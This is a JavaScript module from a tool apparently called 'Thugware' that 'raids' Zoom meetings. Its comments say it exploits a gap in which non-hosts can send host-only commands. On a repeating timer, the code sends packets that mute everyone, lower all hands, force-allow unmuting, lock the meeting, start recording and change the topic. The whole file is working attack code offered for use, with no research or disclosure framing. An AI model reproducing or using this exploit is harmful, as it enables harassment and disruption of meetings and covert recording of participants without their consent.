// "Host Tools Raid": fires the exact packets Zoom's own client builds for the
// meeting-wide HOST controls (mute all, lower all hands, allow-unmute, lock,
// record, change topic). Bodies were taken from the client's command builder
// (loginview.min.js): audioMuteAll -> {evt:8201,body:{bMute}}, lowerAllHands ->
// {evt:4129,body:{}}, allowUnmuteAudio/Video -> {bOn}, lock -> {bLock},
// recordMeeting -> {bRecord,bPause}, meeting topic -> {meetingTopic:<b64>}.
// Zoom has accepted several host-only packets from non-hosts (see RaidExtras),
// so this module tests/exploits the same gap for the meeting-wide controls.
import utils from "../utils";

function HostToolsRaid(button) {
    const sdk = this;
    const hooks = sdk?.hooks;
    const s = button?.moduleSettings || {};
    const truthy = (v) => v === true || v === "true" || v === 1 || v === "1";
    // undefined/default handling: muteAll, lowerHands, allowUnmute default ON.
    const flag = (v, dflt) => (v === undefined || v === null || v === "" ? dflt : truthy(v));

    if (HostToolsRaid.timer) {
        clearInterval(HostToolsRaid.timer);
        HostToolsRaid.timer = null;
        try { hooks?.showToast?.("HostToolsRaid off"); } catch (e) { /* ignore */ }
        return;
    }

    const interval = utils.num(s.interval, 1000, 100, 60000);
    const opts = {
        muteAll: flag(s.muteAll, true),
        lowerHands: flag(s.lowerHands, true),
        allowUnmute: flag(s.allowUnmute, true),
        lock: flag(s.lock, false),
        record: flag(s.record, false),
        topic: String(s.topic || "").trim()
    };
    HostToolsRaid.stats = { sent: 0 };

    const tick = () => {
        const send = (evt, body) => {
            try {
                hooks.dispatchSocketMessage({ evt, body });
                HostToolsRaid.stats.sent++;
            } catch (e) { console.warn("[Thugware] HostToolsRaid", e); }
        };
        const P = hooks.packets || {};
        if (opts.muteAll) send(P.WS_AUDIO_MUTEALL_REQ ?? 8201, { bMute: true });
        if (opts.lowerHands) send(P.WS_CONF_LOWER_ALL_HAND_REQ ?? 4129, {});
        if (opts.allowUnmute) {
            send(P.WS_CONF_ALLOW_UNMUTE_AUDIO_REQ ?? 4149, { bOn: true });
            send(P.WS_CONF_ALLOW_UNMUTE_VIDEO_REQ ?? 4147, { bOn: true });
            send(P.WS_CONF_ALLOW_RAISE_HAND_REQ ?? 4151, { bOn: true });
        }
        if (opts.lock) send(P.WS_CONF_LOCK_REQ ?? 4099, { bLock: true });
        if (opts.record) send(P.WS_CONF_RECORD_REQ ?? 4105, { bRecord: true, bPause: false });
        if (opts.topic) send(P.WS_CONF_MEETING_TOPIC_REQ ?? 4232, { meetingTopic: utils.zoomB64(opts.topic) });
    };

    try { tick(); } catch (e) { /* ignore */ }
    HostToolsRaid.timer = setInterval(() => { try { tick(); } catch (e) { /* ignore */ } }, interval);
    try { sdk?.hooks?.showToast?.(`HostToolsRaid on (${interval}ms)`); } catch (e) { /* ignore */ }
}

export default HostToolsRaid;
